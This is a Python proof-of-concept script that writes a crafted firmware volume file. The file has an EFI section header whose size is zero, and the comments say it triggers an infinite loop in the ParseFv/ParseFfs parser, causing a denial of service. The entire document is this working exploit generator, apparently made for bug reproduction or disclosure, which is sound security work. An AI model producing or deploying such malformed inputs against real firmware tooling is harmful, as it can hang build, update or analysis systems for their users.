import os
import struct

# Create a malformed FSP binary that triggers an infinite loop in ParseFv
# EFI_COMMON_SECTION_HEADER.Size = 0

def create_malformed_fv_section(filename):
    # EFI_FIRMWARE_VOLUME_HEADER
    fv_header = bytearray(b'\x00' * 16) # ZeroVector
    fv_header += b'\x00' * 16 # FileSystemGuid
    fv_header += struct.pack('<Q', 0x1000) # FvLength
    fv_header += b'_FVH' # Signature
    fv_header += struct.pack('<I', 0) # Attributes
    fv_header += struct.pack('<H', 0x48) # HeaderLength
    fv_header += struct.pack('<H', 0) # Checksum
    fv_header += struct.pack('<H', 0) # ExtHeaderOffset
    fv_header += b'\x00' # Reserved
    fv_header += b'\x02' # Revision
    fv_header += b'\x00' * (0x48 - len(fv_header))

    # FFS File Header at offset 0x48
    ffs_header = b'\x00' * 16 # Name
    ffs_header += b'\x00' # IntegrityCheck.Header
    ffs_header += b'\x00' # IntegrityCheck.File
    ffs_header += b'\x02' # Type (EFI_FV_FILETYPE.FREEFORM)
    ffs_header += b'\x00' # Attributes
    ffs_header += struct.pack('<I', 0x100)[0:3] # Size (24-bit)
    ffs_header += b'\x00' # State

    # EFI_COMMON_SECTION_HEADER with Size = 0 at offset 0x48 + 0x18 = 0x60
    # This will trigger the infinite loop in ParseFfs (called by ParseFv)
    section_header = struct.pack('<I', 0)[0:3] # Size = 0
    section_header += b'\x01' # Type

    fv_data = fv_header + ffs_header + section_header
    fv_data += b'\x00' * (0x1000 - len(fv_data))

    with open(filename, 'wb') as f:
        f.write(fv_data)

if __name__ == '__main__':
    create_malformed_fv_section('dos_fv_section.fd')
    print("Created dos_fv_section.fd")
